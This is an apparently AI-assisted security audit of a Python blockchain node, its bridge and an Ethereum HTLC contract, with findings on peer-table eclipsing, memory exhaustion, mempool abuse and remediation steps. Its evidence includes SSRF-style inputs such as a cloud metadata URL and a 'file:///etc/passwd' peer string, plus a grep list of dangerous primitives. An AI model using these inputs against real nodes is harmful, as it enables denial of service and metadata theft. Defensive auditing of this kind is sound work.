# Pre-mainnet security audit — 2026-11-28

| | |
| --- | --- |
| **Auditor** | DeepSeek (AI-assisted review), steered and spot-checked by the project owner |
| **Date** | 2026-11-28 |
| **Target** | commit `1f143a7` (branch `main`) |
| **Scope** | `src/sccp/**` (Python node, chain, protocol, bridge, CLI) and `contracts/EthHtlc.sol` |
| **Out of scope** | `src/web/**`, `deploy/**` beyond the nginx proxy stanza, the relay's behaviour under load, third-party dependencies beyond a pinning review, and the Ethereum network itself |
| **Method** | Manual review against `docs/design/PROTOCOL.md` and `docs/design/THREAT_MODEL.md`, targeted grep sweeps for dangerous primitives, four dynamic proof-of-concept scripts, and the existing unit-test suite |
| **Baseline** | `pytest tests/unit/test_gossip.py` → 19 passed; `pytest tests/unit/test_api.py tests/unit/test_faucet.py` → 42 passed |

This is a *pre-mainnet readiness* review of the code as it exists on the commit
above. It is not a replacement for an external audit of the consensus-critical
paths and the bridge contract, which `docs/design/IMPLEMENTATION_PLAN.md` still
lists as outstanding.

---

## 1. Summary

| ID | Severity | Area | Finding |
| --- | --- | --- | --- |
| F-01 | **High** | P2P / availability | `peer` gossip is applied with no signature check, so an anonymous HTTP client can fill the 64-slot peer table with attacker URLs and suppress honest peers (eclipsing, plus a latent SSRF surface). |
| F-02 | **High** | HTTP / availability | No request-body limit exists anywhere in the stack; a single unauthenticated `POST /v1/gossip` of 33.6 MB is accepted (`200`) and grows RSS by ~200 MB. |
| F-03 | Medium | HTTP / availability | No rate limiting or concurrency control on the expensive write routes; admitting a proof runs hybrid signature verification and a full PGN replay on a threadpool worker. |
| F-04 | Medium | Mempool / availability | The mempool has no byte or entry cap and `min_fee` is flat (1000 units = 0.00001 ZQWX) regardless of size; pending proofs retain up to 256 KiB of PGN each and pay no fee at all. |
| F-05 | Medium | P2P / input validation | Peer URLs are accepted as arbitrary strings — no scheme allowlist, no host check, no length cap — and are returned verbatim by `GET /v1/peers` and placed in every fanout plan. |
| F-06 | Low | P2P / robustness | The peer table never evicts or expires entries, and `PeerTable.add` raises inside `record_failure`/`record_success`, so a full table also disables failure accounting and banning. |
| F-07 | Low | P2P / DoS | The dedupe cache is a single 4096-entry set shared by every kind; an attacker can evict a victim's object ids by pushing unrelated ones. |
| F-08 | Low | Faucet | The per-client faucet limit is keyed on `request.client.host`, which is only trustworthy while uvicorn's proxy-header trust is configured and the node is not also exposed directly. |
| F-09 | Low | Bridge | The order book places no upper bound on `eth_timelock`, so a taker can force a maker into an extremely long ZQWX lock or kill the order. |
| F-10 | Info | Solidity | `EthHtlc.sol` notes: checks-effects-interactions is respected and no reentrancy guard is needed; `LockExists` is unreachable; the timelock and the lock set are unbounded. |
| F-11 | Info | Bridge | The node trusts the operator's Ethereum RPC for lock state and confirmation depth; a documented trust boundary that is not exploitable without a compromised endpoint. |
| F-12 | Info | Local files | Transcript and matchmaker state are written with default (umask) permissions. |
| F-13 | Info | Documentation | `PROTOCOL.md` §14.2 and §14.3 and `THREAT_MODEL.md` describe peer handling more strongly than the code implements it. |

Two findings are High because they are remote, unauthenticated and cheap, and both
have a lasting effect on a public node (F-01 until restart, F-02 until the process
is OOM-killed). Neither breaks consensus: a node that loses its peer table still
validates every block it does receive, and no transaction or proof can be forged
through either path. They are availability findings, which is exactly the asset
`THREAT_MODEL.md` §1.6-1.7 names ("network liveness", "honest miners' time").

Severity definitions used here:

- **High** — an unauthenticated remote attacker can deny service or corrupt node
  state for the network at no realistic cost.
- **Medium** — the same, but with a real cost, a precondition, or a bounded effect.
- **Low** — defence in depth: the impact needs another bug, a misconfiguration or
  a privileged position.
- **Info** — an observation, a hardening suggestion, or a documentation mismatch.

---

## 2. Scope and coverage

Reviewed line by line or in full:

- `protocol/models.py`, `protocol/commitments.py`, `protocol/verification.py`,
  `protocol/transcript.py`, `protocol/clocks.py`
- `chain/state.py`, `chain/tx.py`, `chain/mempool.py`, `chain/genesis.py`,
  `chain/chain.py`, and the DEX call sites in `chain/dex.py`
- `crypto/pq.py`, `crypto/address.py`, `crypto/wallet.py`, `crypto/keys.py`
- `node/app.py`, `node/service.py`, `node/p2p.py`, `node/routes.py`, `node/faucet.py`
- `bridge/eth.py`, `bridge/config.py`, `bridge/orders.py`
- `cli.py`, `config.py`
- `contracts/EthHtlc.sol`
- `docs/design/{PROTOCOL,THREAT_MODEL,IMPLEMENTATION_PLAN}.md`, `docs/README.md`

Grep sweeps (no hits in `src/sccp` unless noted):

| Sweep | Result |
| --- | --- |
| `eval(`, `exec(`, `pickle`, `yaml.load`, `subprocess(..., shell=True)` | none |
| `verify=False`, `ssl._create_unverified_context`, `check_hostname = False` | none; `httpx.Client` defaults are used (`node/service.py:1486`) |
| `random.` in `chain/`, `protocol/` | none; the only `random.Random` is gossip fanout (`node/p2p.py:282`) |
| `time.time()` in `chain/`, `protocol/` | none; the wall clock is injected through `clock` callables and `unix_now` |
| Mnemonic and keystore writes | `crypto/wallet.py:608,615,619` create and re-chmod `0o600` |

Not reviewed in depth: `src/web/**`, `deploy/**` beyond the nginx API stanza,
`tests/**` beyond the tests cited below, and the economics of bonds and rewards.

---

## 3. Findings

### F-01 (High) — An anonymous client can fill and hold the peer table

**Where.** `src/sccp/node/service.py:1372-1376` (`apply_gossip`, the `peer` branch),
`src/sccp/node/service.py:1397-1399` (signature check only when the key is known),
`src/sccp/node/app.py:590-598` (`POST /v1/gossip`), `src/sccp/node/p2p.py:184-226`
(`PeerTable`, `add` at :201).

**What happens.** `handle_gossip` verifies the envelope signature only when the
sender's public key is registered in the ledger:

```python
key = public_key or self.known_public_key(envelope.sender)
if key is not None:
    verify_envelope(envelope, network=self.params.network_id, public_key=key)
```

The docstring justifies this: unknown senders "may still relay blocks, proofs and
transactions because those carry their own signatures and are re-validated by the
ledger". That reasoning holds for `transaction`, `proof` and `block` envelopes. It
does **not** hold for `peer` envelopes, whose only content is a URL:

```python
else:
    url = payload.get("url")
    if not isinstance(url, str) or not url:
        raise GossipError("a peer envelope needs a url")
    self.peers.add(url, address=envelope.sender, now=self.clock())
```

There is no registered-key check, no allowlist, and no evidence that the sender
controls the URL. `PeerTable.add` refuses to grow past `max_peers` (64) and never
evicts, so the first 64 URLs to arrive own the table.

**Impact.** Two concrete effects:

1. *Eclipsing.* Honest peers can no longer be recorded: `POST /v1/gossip` answers
   `400 peer table is full (64 peers)` for every honest peer URL, and
   `record_success`/`record_failure` raise for URLs outside the table, so a real
   peer can neither be promoted nor banned. `eligible()` returns the 64 junk
   entries, so every `GossipResult.fanout` the node hands back names four
   attacker-chosen URLs, and `GET /v1/peers` shows a table that is entirely junk.
   The plan is advisory: nothing in this tree dials it (the only dialer is
   pull-sync from `--peer` URLs), but it is the field a relaying client acts on,
   so a conforming relay forwards to the attacker's addresses while the honest set
   is gone. The state lasts until restart (the table is in memory; there is no
   `peers.json`).
2. *A latent SSRF surface.* Stored URLs are emitted unchanged by `GET /v1/peers`
   and in `GossipResult.fanout`, and the table is the natural place for a future
   discovery dialer to look. Today the only dialer is `sccp node run --peer URL`
   (`node/service.py:1514-1537`), which does not consult the table, so this is not
   an SSRF yet — but the table does legitimise `http://169.254.169.254/...` as a
   peer.

**Evidence.** `POST /v1/gossip` from an address with no registered key and
signature `"00" * 64` (appendix A.1):

```
known key for sender: None
first post: (200, '{"network":"devnet","kind":"peer","object_id":"http://169.254.169.254/latest/meta-data/","duplicate":false,"fanout":["ht')
accepted junk URLs: 63, next status: 400 body: {"detail":"peer table is full (64 peers)"}
reported peers: 64
sample: ['http://169.254.169.254/latest/meta-data/', 'http://junk0.example/', 'http://junk1.example/']
```

The same effect through `NodeService.handle_gossip` directly (appendix A.2) shows
the fanout consequence:

```
sender: sccpt1qx8k03sjcxrna0g7tnkae0u23738x0rhkrg98634atwrmqn7yz6e7cxts04 | known key: None
accepted: http://169.254.169.254/latest/meta-data/ | table: [('http://169.254.169.254/latest/meta-data/', 'sccpt1qx8k03sjcxrna0g7tnkae0u23738x0rhkrg98634atwrmqn7yz6e7cxts04')]
stopped at junk 63: GossipError: peer table is full (64 peers)
table size: 64 | fanout targets: ('http://junk5.example/', 'http://junk22.example/', 'http://junk31.example/', 'http://junk57.example/') (cap 4)
```

Note the recorded sender address: it is the address of a key the attacker
generated and never registered. The node stored it as that peer's identity.

**Why the existing tests miss it.** The suite already exercises this branch without
noticing. `MINER` (`tests/unit/test_gossip.py:38`) is a fixed key that devnet
genesis does *not* register, so the peer-envelope test (`:197-219`) posts an
envelope signed by an unregistered key and asserts only that `http://new` was
stored — exactly the behaviour reported here. The one test that asserts a
rejection (`:239-251`) signs with `FAUCET`, which devnet genesis does register, so
it takes the verified branch, and the explicit-key test (`:254-261`) supplies the
key as an argument. Nothing asserts that an unregistered sender cannot introduce a
peer.

**Remediation.**

1. Require a verified envelope for the `peer` kind: a sender whose key is not in
   the ledger, or whose signature is invalid, may relay `transaction`, `proof` and
   `block` but may not introduce peers. This is a two-line change in
   `handle_gossip`/`apply_gossip` and closes the reported exploit.
2. Validate the URL before it reaches the table (F-05): scheme allowlist
   (`http`/`https`), a parsed host, a length cap, no userinfo, and a refusal of
   loopback/link-local/private ranges unless a devnet flag permits them (a local
   devnet runs entirely on loopback).
3. Give the table a trust tier and an eviction policy (F-06): operator-seeded and
   verified peers are pinned; unverified ones live in a small pool that is evicted
   first and expires on its own.

`docs/design/IMPLEMENTATION_PLAN.md:105` already tracks "Harden peer networking".
F-01, F-05 and F-06 are the concrete instances of that item and should be fixed
ahead of the broader work, because they are cheap and because the only workaround
today (restart) is invisible to an operator.

### F-02 (High) — No request-body limit, so one POST is one memory exhaustion

**Where.** `src/sccp/cli.py:1610` (node), `:1410-1414` (matchmaker), `:1709`
(witness): every server is started with default uvicorn settings. `node/app.py:590-598`
declares `POST /v1/gossip` with no size guard, and the same is true of
`POST /v1/tx`, `POST /v1/proofs`, `POST /v1/blocks` and `POST /v1/faucet`.

**What happens.** FastAPI/Pydantic read the whole body before validating anything,
and neither uvicorn nor Starlette imposes a default cap. `GossipEnvelope.payload`
is typed `dict[str, object]` (`node/p2p.py:75`), so any JSON of any size parses.
Peak resident memory grows at roughly 6x the body size (`bytes` → `str` → parsed
`dict` copies).

**Evidence.** Appendix A.3 posts three bodies of increasing size to `/v1/gossip`
with `TestClient` (client and server in one process, so the RSS figure covers
both):

```
body=1.0MB  status=200 elapsed=0.01s peak_rss=73MB  mempool=0 peers=1
body=8.4MB  status=200 elapsed=0.01s peak_rss=114MB mempool=0 peers=1
body=33.6MB status=200 elapsed=0.05s peak_rss=274MB mempool=0 peers=1
```

Thirty-three megabytes of JSON is accepted with `200` in about 50 ms and lifts peak
RSS by ~200 MB over the 1 MB baseline (the exact peaks move a few MB between runs).
Nothing in the code imposes a limit, so the only ceiling is the machine's memory:
on a 2 GB VM roughly ten concurrent requests kill the node. Uvicorn's default
keep-alive lets one connection repeat this indefinitely.

**Deployment caveat — why this is not "the public site is down today".** The
documented public path is nginx → `127.0.0.1:8645`
(`deploy/explorer/nginx.conf:56-64`), and nginx's default
`client_max_body_size` of 1 MB applies because that stanza does not override it.
So the *proxied* API is capped at 1 MB today. That mitigation is
deployment-specific and fragile:

- `docker-compose.yml:85` publishes `8645:8645` on `0.0.0.0`, which bypasses
  nginx entirely whenever the host firewall allows it.
- Any node reached directly (`sccp node run --host 0.0.0.0` on a devnet, a
  container-to-container peer, a second front end) has no cap at all.
- 1 MB is still ~150x a legitimate gossip envelope, and nginx buffers the body
  before forwarding, so the proxy absorbs the blow-up rather than preventing it.

**Remediation.**

1. Add an explicit body cap for every `POST` route: a small ASGI middleware that
   checks `Content-Length`, rejects it above a per-route limit, and enforces the
   same limit while streaming (content-length can lie or be absent). Suggested:
   8 KiB for `/v1/faucet` and peer envelopes, 256 KiB for `/v1/proofs` (a PGN may
   legitimately be 256 KiB — `config.py:691`), ~160 KiB for `/v1/tx` (128 KiB cap
   plus envelope), 2 MiB for `/v1/blocks`.
2. Set `--limit-concurrency` and `--timeout-keep-alive` on the uvicorn call, and
   set `client_max_body_size` explicitly in `deploy/explorer/nginx.conf:56`
   instead of relying on the default.
3. Add a regression test that posts an oversized body to each write route and
   asserts `413`.

---

### F-03 (Medium) — Expensive ingest is free to request

**Where.** `src/sccp/node/app.py:590` (`/v1/gossip`) and the `POST /v1/tx`,
`POST /v1/proofs`, `POST /v1/blocks` routes in the same module;
`src/sccp/chain/mempool.py:177-197` (`add_proof` → `_check_proof`);
`src/sccp/node/service.py:1281-1289` (`announce_proof`).

**What happens.** Admitting a proof runs the block's whole proof checklist at
admission time by design — `Mempool.add_proof` documents that "expensive chess
replay therefore happens at admission". That is the right consensus decision, but
it means one HTTP request costs a PGN parse, a full legal-move replay, opening
checks and a hybrid (Ed25519 + Dilithium-class) signature verification. There is
no per-IP budget, no concurrency limit, and no proof-of-work or fee before the
work is done: `/v1/proofs` accepts the body and only fails after validating it.
FastAPI runs `def` handlers on the AnyIO threadpool (40 tokens by default — the
`CapacityLimiter(40)` in `anyio/_backends/_asyncio.py:3252-3259` of the installed
anyio 4.16), so an attacker needs only ~40 concurrent requests to saturate every
worker, at which point even `GET /v1/status` queues behind them.

**Impact.** Cheap CPU and threadpool exhaustion on a public node. It also makes
the node a useful amplifier: each request can force a 256 KiB PGN replay
(`config.py:691`) for the cost of sending 256 KiB.

**Remediation.** Per-remote-address token buckets on the write routes (a fixed
window is enough); a smaller, separate concurrency limit for proof admission
(a semaphore around `announce_proof`); and rejecting proofs whose declared
`game_hash`/`proof_id` is already known *before* running the checklist (the
mempool dedupes, but only after `add_proof` has begun). `IMPLEMENTATION_PLAN.md:105`
covers this under "transport rate limiting"; it is worth doing before mainnet
because it is the cheapest way to take a node down from a single laptop.

### F-04 (Medium) — Mempool growth is bounded only by the attacker's patience

**Where.** `src/sccp/chain/mempool.py:114-159` (`add_transaction`) and `:177-197`
(`add_proof`), `src/sccp/chain/tx.py:1378-1379` (flat `min_fee` check),
`src/sccp/config.py:679,691-692` (`min_fee=1_000`, `max_pgn_bytes=262_144`,
`max_tx_bytes=131_072`).

**What happens.** Nothing caps the pool: not entry count, not total bytes. The cost
side is a flat floor, `tx.fee < params.min_fee` with `min_fee = 1000` units
= 0.00001 ZQWX, applied regardless of size — and an entry is genuinely large: the
hybrid signature is 6,748 hex characters, so a first-use transfer serialises to
10,979 bytes and costs the node about 13 KB of RSS (A.4). Pending
proofs are worse: `WinProof.pgn` is capped at 262,144 characters
(`protocol/models.py:480,526`), a proof carries **no fee at all**, and the mempool
holds the parsed `WinProof` — including the 256 KiB PGN string — until it is mined
or evicted.

**Impact.** A registered miner (registration is permissionless and bonded) can
hold hundreds of megabytes of node memory with individually *valid* proofs: each
needs a distinct `game_hash`, but distinct legal games of `min_plies` plies with
annotations are cheap to generate offline. The pool is drained only at the block
rate — `required_proofs(...)` is `wins_required` (`chain/block.py:201-205`), and
the 1 MiB block cap (`config.py:690`, enforced at `chain/block.py:724-725`) means
only a handful of 256 KiB PGNs fit in one block — so a miner can add proofs far
faster than the chain settles them.

Transactions are the same lever at a smaller scale, and the fee does not scale
with what an entry costs. Unknown payload keys are rejected and text fields are
capped at 256 characters (`chain/tx.py:75,256-264`, `ALLOWED` at `:396-448`), so a
transaction cannot be padded to its 128 KiB ceiling — but it needs no padding. A
hybrid signature alone is 6,748 hex characters and a first-use transfer adds a
3,970-character public key, so `build_transfer` serialises to 10,979 bytes, and
400 pending transfers cost 5.0 MB of RSS when replayed through `Mempool` (12.6 to
12.9 KB per entry over two runs). At `min_fee` = 1000 units, 1 ZQWX of held
balance (100,000 entries) buys more than a gigabyte of pool memory, and the fee is
only *charged* when a block includes the entry, so an unmined entry costs the
attacker nothing beyond tying up its own funds.

**Mitigation already present.** Every admitted entry is signature-checked and
applied to the projection, so this is resource abuse, not state corruption; and
`select_transactions` respects `max_block_bytes`, so the chain itself does not
bloat.

**Remediation.** A byte cap on the pool (e.g. 8 MiB of transactions and 8 MiB of
proofs) with deterministic eviction (lowest fee rate, then oldest), plus a
size-proportional minimum fee (`min_fee + ceil(size / 1024) * unit`). Because
`min_fee` and the fee schedule are consensus parameters, changing the formula is a
parameter/version bump; the byte cap is local policy and can ship first.

---

### F-05 (Medium) — Peer URLs are unvalidated strings

**Where.** `src/sccp/node/p2p.py:161-165` (`object_id_of`, `peer` branch),
`src/sccp/node/service.py:1373-1376`, `src/sccp/node/app.py:600-604`
(`GET /v1/peers`), `src/sccp/node/service.py:1470-1511` (`HttpPeerClient`).

**What happens.** The only validation of a peer URL is "is a non-empty string". It
becomes the object id (so it is echoed as `object_id` in the response), the table
key, the `PeerRecord.url`, a field of `GET /v1/peers`, and an entry in every
`GossipResult.fanout`. There is no length cap, no scheme check, no host check, no
port check and no normalisation, so `"file:///etc/passwd"`, a 100 KiB "URL" and
`"http://user:pass@host/"` are all accepted and re-published. `HttpPeerClient`
would happily `GET` such a base URL — it concatenates `f"{self.base_url}{path}"`.

**Impact.** Today: attacker-chosen strings are published to every API client and
returned in responses (the explorer renders only a *count*, so there is no XSS).
The latent issue is SSRF the moment anything dials the table — a discovery loop, a
health checker, or an operator script that iterates `/v1/peers`.

**Remediation.** Parse with `urllib.parse.urlsplit`; require `http`/`https`, a
host, no userinfo and no fragment; cap the length (≤ 255); reject loopback,
link-local, multicast and private ranges unless an explicit devnet flag is set;
store the normalised form so two spellings cannot occupy two slots.

---

### F-06 (Low) — A peer table with no eviction and a throwing `add()`

**Where.** `src/sccp/node/p2p.py:184-253`.

**What happens.** `PeerTable.remove` (:224) exists and is never called from `src/`
(grep: only `tests/unit/test_gossip.py` constructs `PeerTable`), there is no TTL on
`last_seen`, and `eligible()` (:250) filters only on `banned_until`, so entries
live for the process's lifetime. Worse, `record_success` and `record_failure` both
call `self.add(...)`, which raises `GossipError("peer table is full")` for an
unknown URL. So once the table is full — trivially, per F-01 — the node can no
longer record a success or a failure for any peer outside it, and the ban
mechanism `PROTOCOL.md` §14.3 describes stops working for exactly the peers that
need banning.

**Remediation.** Separate the concerns: `record_failure`/`record_success` must not
require a table slot (return `None` or a detached record for an unknown URL); add
`remove` when `MAX_PEER_FAILURES` reaches a ban threshold; add a `last_seen` TTL
sweep; and reserve slots for verified peers (F-01 item 3).

---

### F-07 (Low) — The dedupe cache is shared and attacker-evictable

**Where.** `src/sccp/node/p2p.py:57,256-276`.

**What happens.** One `GossipCache` holds 4096 `(kind, object_id)` pairs for all
kinds and evicts in insertion order. Pushing 4096 unseen ids (self-signed
envelopes of any kind — e.g. `peer` envelopes with unique URLs — or cheap invalid
transactions that still receive an id) empties the cache, after which any object
is "new" again. The cache does not gate fanout (`handle_gossip` computes the plan
unconditionally, duplicate or not), so its only job is to stop re-application: an
evicted id is re-applied, re-validated and re-fanned-out in full.

**Impact.** Bandwidth amplification only: every re-applied transaction, proof and
block is re-validated by the ledger, so nothing is double-spent. It does mean the
cache cannot be counted on as a DoS control.

**Remediation.** Per-kind caches, a separate larger cache for `block`/`proof` ids,
and a per-sender quota before an id is inserted.

### F-08 (Low) — Faucet client identity depends on proxy-header trust

**Where.** `src/sccp/node/app.py:547` (`client = http_request.client.host`),
`src/sccp/node/faucet.py:91-111`.

**What happens.** The faucet's `client_grants` limit (5 per hour) is keyed on the
ASGI `client` tuple. With uvicorn 0.54, `proxy_headers=True` and
`forwarded_allow_ips="127.0.0.1,::1"` are the defaults, so when the node is reached
through the local nginx (`deploy/explorer/nginx.conf:60` sets
`X-Forwarded-For $proxy_add_x_forwarded_for`) the effective client is the real
remote address: uvicorn walks the header right-to-left and returns the first
untrusted host, so a client-supplied prefix cannot spoof it. Checked against the
installed `uvicorn/middleware/proxy_headers.py`
(`_TrustedHosts.get_trusted_client_address`).

The assumption breaks if an operator sets `FORWARDED_ALLOW_IPS=*` (common in
container deployments), terminates TLS at a proxy that does not append to
`X-Forwarded-For`, or exposes `8645` directly while a proxy is also trusted. In the
first case uvicorn sets `always_trust` (:109) and `get_trusted_client_address`
returns the *leftmost* entry (`proxy_headers.py:174-177`), which the client writes,
so anyone can mint a fresh identity per request.

Two smaller notes in the same code: `_address_last` and `_client_history` are never
pruned (one entry per successful recipient and per client for the process's
lifetime — growth is bounded by the faucet's balance, so this is hygiene rather
than a vector), and `_client_history` inserts an entry for a client before the
grant is decided, so a rejected client still owns a deque until the window passes.

**Remediation.** Pin `forwarded_allow_ips` explicitly in the deploy docs and the
service unit (`--forwarded-allow-ips 127.0.0.1`), note the trusted-proxy
requirement in `docs/operations/RUNBOOK.md`, and add a periodic sweep of expired
limiter entries.

---

### F-09 (Low) — Bridge order book accepts arbitrarily long ETH timelocks

**Where.** `src/sccp/bridge/orders.py:131-162` (`sccp_timelock_height`),
`:274-296` (`verify_take`), `:376-393` (`OrderBook.take`, lower-bound check at :385).

**What happens.** `sccp_timelock_height` derives the SCCP expiry from the ETH one:
`blocks_until_eth = (eth_timelock - now) // target_block_seconds`, then
`height = current_height + blocks_until_eth - margin`. There is a lower bound
(`safe_blocks >= 1`, and the height must clear the maker's `min_sccp_timelock`) but
no upper bound, and `verify_take` only rejects `eth_timelock <= now`. A taker can
therefore take an order naming `eth_timelock = now + 10 years`; the maker must
either lock ZQWX until then or abandon the order, and `take_for` then refuses every
further take (`"that order already has a taker"`), so the order is dead until it
expires.

**Why it is only Low.** The attacker must actually lock the ETH leg first
(`EthHtlc.lock` with their own ether) and keep it locked for the whole period, so
the grief costs real capital; and the maker can publish a fresh order
(`MAX_ORDERS_PER_MAKER`). It is still worth a bound: a bridge order is not a
ten-year instrument.

**Remediation.** Cap `eth_timelock` at `now + max_eth_timelock` (a per-environment
constant, e.g. 24 hours on testnet / 7 days on mainnet) in `verify_take`, and cap
the derived `sccp_timelock_height` by the same rule so both sides agree. Also let a
maker withdraw an untaken order instead of only waiting for expiry.

---

### F-10 (Info) — `contracts/EthHtlc.sol` review notes

Reviewed in full (`lock` :55, `claim` :93, `refund` :109, `getLock` :125,
`receive` :130). The parts that matter for funds:

- **Reentrancy.** `claim` and `refund` both set state before transferring
  (`claimed = true` / `refunded = true` at :100/:116, transfer at :103/:119) and
  re-check `AlreadyClosed` at :96/:112. Checks-effects-interactions is respected, so
  a re-entrant beneficiary or depositor cannot double-claim, and a reentrancy guard
  is not needed. `receive()` reverts (`NoEther`), so stray ether cannot enter
  unattributed.
- **`LockExists` (:78) is unreachable.** `id` mixes `_nonces[msg.sender]++`, so two
  locks by one sender can never collide. Dead code, not a bug.
- **No cap on `timelock` (:63).** Only `timelock <= block.timestamp` is rejected, so
  a depositor can lock ether until `2^64-1`. Their own funds, no third-party
  impact, but it interacts with F-09 at the order-book layer.
- **`claim` pays with all available gas (:103).** A beneficiary contract that
  reverts (or burns gas) makes the lock unclaimable; `refund` after the timelock
  still returns the ether to the depositor, so funds are delayed, not lost. The
  depositor picks the beneficiary, so this is self-inflicted.
- **Storage grows without bound.** `_locks` is never pruned and each `lock` writes
  seven slots. Spam costs real gas and burdens only the contract's own storage, so
  it is an economic note rather than a vulnerability.
- **`lock` is not restricted to a bridge operator.** Anyone can lock; the SCCP side
  decides which locks it credits, so this is intentional.

`IMPLEMENTATION_PLAN.md:99` already lists an external audit plus a published static
scan for this file. Nothing here replaces that: the contract is small and reads
correctly, but "no external review" remains an open mainnet gate.

### F-11 (Info) — The bridge trusts the operator's Ethereum RPC

**Where.** `src/sccp/bridge/eth.py:203-227` (`wait_for_receipt`), `:256-281`
(`get_lock`), `:284-307` (`verify_lock`), `:157-188` (`send_transaction`).

`wait_for_receipt` counts confirmations as `block_number(url) - mined + 1` and never
checks that `mined` is not in the future, that the receipt's `to` is the expected
contract, or that `from` is the expected sender. `get_lock` decodes seven ABI words
and trusts them. `send_transaction` uses `eth_sendTransaction`, i.e. the RPC must
hold unlocked accounts.

All of this is the documented trust boundary (`bridge/config.py:1-8`: consensus
must not depend on a third-party RPC). A compromised or buggy endpoint can make
this node believe a lock exists, or that a deposit is final, which matters to
whoever trades against it. Recommendations, all cheap: assert `mined <= tip`,
assert the receipt's `to`/`from`, require an exact 224-byte `getLock` return, and
prefer a locally signed transaction over an unlocked account for anything but a
devnet.

---

### F-12 (Info) — Transcript and matchmaker files use default permissions

**Where.** `src/sccp/protocol/transcript.py:755-769` (`save_transcript`),
`src/sccp/miner/matchmaker.py:790-800`.

Both write a `.tmp` sibling with `Path.write_text`, so the file inherits the
process umask (typically `0644`). Transcripts contain both players' addresses and
the full game; matchmaker state contains round timing. No key material is involved
— keystores are `0600` (`crypto/wallet.py:608,615,619`) — so this is hygiene on a
shared host, not a secret leak.

**Remediation.** `os.open(..., 0o600)` plus `os.replace`, matching the keystore
pattern already in the codebase.

---

### F-13 (Info) — Documentation describes stronger peer handling than the code

Three mismatches, worth fixing because operators and auditors read these as
contract:

1. `docs/design/PROTOCOL.md:1482-1486` says an unknown sender "may still relay
   blocks, proofs and transactions because those carry their own signatures". True,
   but it does not say that `peer` envelopes have no such signature, and the reader
   concludes the rule is safe for every kind. This is the documentation half of
   F-01.
2. `docs/design/PROTOCOL.md:1511-1514` says "the peer table bans an address that
   keeps failing". The table records bans but nothing removes a banned entry, and
   `record_failure` throws once the table is full (F-06).
3. `docs/design/THREAT_MODEL.md:33` names "network liveness" as an asset while the
   gossip path has no rate limit or body cap (F-02/F-03) and the peer table has no
   eviction (F-06). §1.7 ("an attacker must not be able to make honest nodes burn
   unbounded CPU on garbage") is not yet met by the transport.

---

## 4. Verified controls

These were checked and found sound; they are listed so the next reviewer does not
repeat the work.

- **No unsigned state change.** Every transaction is signature-checked against the
  registered hybrid key before the nonce is examined (`chain/tx.py:1363-1364`), so a
  forger cannot probe nonce state. Every accepted transaction forbids unknown
  payload keys (`chain/tx.py:326-329`, `ALLOWED` at :396-448) and caps every text
  field at 256 characters (`:75,256-264`), which is what keeps the flat fee from
  being paired with arbitrary padding; the largest legal transaction is the
  ~11 KB hybrid signature plus a first-use public key, not the 128 KiB cap.
- **Canonical encoding.** Payloads that do not re-canonicalise are rejected
  (`chain/tx.py:1360-1361`); txids, proof ids, block hashes and peer ids are always
  recomputed from content (`node/p2p.py:144-168`).
- **Mempool bookkeeping.** `(sender, nonce)` uniqueness, per-entry txid
  re-verification during maintenance, deterministic re-projection
  (`chain/mempool.py:54-65,161-169`).
- **Consensus determinism.** No `random`, no wall-clock reads and no locale- or
  platform-dependent formatting in `chain/` or `protocol/`; time enters through
  injected `clock` callables and block timestamps. `chain/genesis.py` derives the
  faucet key deterministically from the network id, so a faucet key is public by
  construction and only testnets allow one (`node/faucet.py:82-83`).
- **Key handling.** Keystores are created `O_EXCL` at `0600` and re-chmodded on
  write (`crypto/wallet.py:608-619`); no `random`-module use in key derivation; the
  library never writes a mnemonic.
- **No obvious code execution.** No `eval`/`exec`/`pickle`/`yaml.load`/`shell=True`
  in `src/sccp`; `httpx` clients use default TLS verification.
- **Contract invariants.** CEI in both value-moving paths; `receive()` reverts; the
  lock `id` mixes `block.chainid` and `address(this)`, so a lock id cannot be
  replayed across chains or across a redeploy at a new address.
- **Faucet core logic.** Per-address cooldown and per-client window are both checked
  before a transaction is built, the address is validated first, and
  `NodeService.faucet_request` holds the write lock for the whole
  check-build-admit sequence (`node/service.py:1272-1273`), so two requests cannot
  race past the cooldown.

## 5. Test coverage gaps this review had to reason around

- The peer-envelope test does post from an unregistered key (`test_gossip.py:197-219`,
  because `MINER` is not a genesis account), but it asserts only that the URL was
  stored, so it would keep passing if the hole widened; nothing asserts a rejection
  (F-01).
- No test asserts a request-body limit, because there is none (F-02).
- No test bounds mempool bytes or entry count (F-04).
- No test rejects a malformed peer URL (F-05) or exercises a full peer table with
  `record_failure` (F-06).
- No test covers an over-long `eth_timelock` (F-09).
- `IMPLEMENTATION_PLAN.md:107` already asks for "multi-node timing and resource
  exhaustion" tests; F-01 to F-04 are what such tests should pin.

## 6. Suggested remediation order

1. **F-01 step 1** — verify `peer` envelopes from unknown senders: small, local,
   removes a remote eclipsing primitive.
2. **F-02** — body limits plus an explicit nginx `client_max_body_size`: small, and
   it also blunts F-03 and F-04.
3. **F-05** and **F-06** — they share `p2p.py` with step 1.
4. **F-03** (rate limits on write routes) and **F-04** (mempool byte caps).
5. **F-08** and **F-09** (configuration and order-book bounds).
6. **F-10/F-11** — commission the external contract audit and the RPC hardening
   that `IMPLEMENTATION_PLAN.md:99` already calls for; this review does not satisfy
   that requirement.

## 7. Limitations

- This was a static review plus four targeted scripts, not a fuzzing campaign.
  `protocol/models.py` and `chain/tx.py` are the right targets for coverage-guided
  fuzzing before mainnet (`IMPLEMENTATION_PLAN.md:195`).
- The timing and memory claims (F-02, F-03, F-04) were measured in-process — the
  first three with `TestClient`, which is enough to show that nothing rejects the
  request but does not model a real socket, keep-alive reuse or TLS termination,
  and F-04 by replaying transfers straight into `Mempool` — so the scripts are
  included for the numbers to be re-taken against a live node.
- No multi-node network was run: the eclipsing impact (F-01) was demonstrated on one
  node's table, which is the unit that matters.
- The cost estimates in F-04 pair a measured per-entry footprint with the configured
  fee; they are not a run of the attack against a live node, and
  `IMPLEMENTATION_PLAN.md:101` ("Calibrate bonds and rewards") is the home for the
  full economic analysis.
- Nothing here should be read as clearing the consensus-critical paths or the bridge
  contract for mainnet. Both remain gated on an external review.

---

## Appendix A — reproduction scripts

All four were run from the repository root with the project virtualenv
(`.venv/bin/python /tmp/repro_*.py`); they import `sccp` directly and need no
network or running node. On this machine they emit one
`StarletteDeprecationWarning` about `httpx` from `fastapi/testclient.py`, which is
unrelated to the findings. Every script was re-run while this report was finalised:
A.1 accepted the same 63 junk URLs and failed with the same `400`, A.3 reported
73/114/274 MB (within noise of the first run), A.4 reported 12.6-12.9 KB of RSS per
entry across two runs, and A.2 differs only in which four junk peers `choose_fanout`
samples.

